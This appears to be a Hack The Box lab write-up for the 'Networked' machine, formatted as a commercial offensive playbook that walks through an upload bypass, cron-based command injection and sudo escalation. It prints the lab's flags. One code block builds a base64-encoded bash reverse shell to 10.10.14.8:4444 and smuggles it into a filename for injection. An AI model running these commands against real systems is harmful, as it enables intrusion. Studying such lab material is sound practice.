# ⚡ SecLabs Playbook: Networked

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Networked** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Networked` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** Which version of Apache is running on the target?

* **Observed Evidence / Output:** 2.4.6

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the relative path of the directory that contains the backup file on the webserver?

* **Observed Evidence / Output:** /backup

![step_02.png](./images/step_02.png)

**After reading the source code of lib.php we see that JPG, GIF, JPEG, and one other extension can be uploaded via the upload function. What is the other extension? (Enter without the .)**

* **Observed Evidence / Output:** png

![step_03.png](./images/step_03.png)

MIME types protect website upload functions from uploading files that are not actually the declared file type. Magic bytes are used to bypass this by appending the bytes to the payload file. What are first eight magic bytes for PNG format? (Give your answer as 16 hex characters)

* **Observed Evidence / Output:** 89504E470D0A1A0A

![step_04.png](./images/step_04.png)

hexedit

![step_05.png](./images/step_05.png)

**On Linux operating systems, users have the ability to schedule tasks to run at a desired period of time. What is the default task scheduler in Linux?**

* **Observed Evidence / Output:** cron

![step_06.png](./images/step_06.png)

**According to the backup of the crontab file for guly, the `check_attack.php` script is executed every how many minutes?**

* **Observed Evidence / Output:** 3

![step_07.png](./images/step_07.png)

**In the** `check_attack.php` **script, there is one variable that can be controlled by us *and* is used in the call of a dangerous function. What is that variable name (including the leading** `$`**)?**

* **Observed Evidence / Output:** $value

![step_08.png](./images/step_08.png)

**Submit the flag located in the guly user's home directory.**

* **Observed Evidence / Output:** e5a5724d0677418e852a52b23e8f35ea

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

```jsx
echo -n 'bash -c "bash -i >& /dev/tcp/10.10.14.8/4444 0>&1"' | base64
cd /var/www/html/uploads
touch 'x;echo YmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC44LzQ0NDQgMD4mMSI= | base64 -d | bash'

```

> **Assessment Query / Target Milestone:** What is the name of the script that guly can run as root without a password?

* **Observed Evidence / Output:** changename.sh

![step_11.png](./images/step_11.png)

**Submit the flag located in root's home directory.**

* **Observed Evidence / Output:** 150cf7faa877b907fe2de2d25514e0c2

![step_12.png](./images/step_12.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
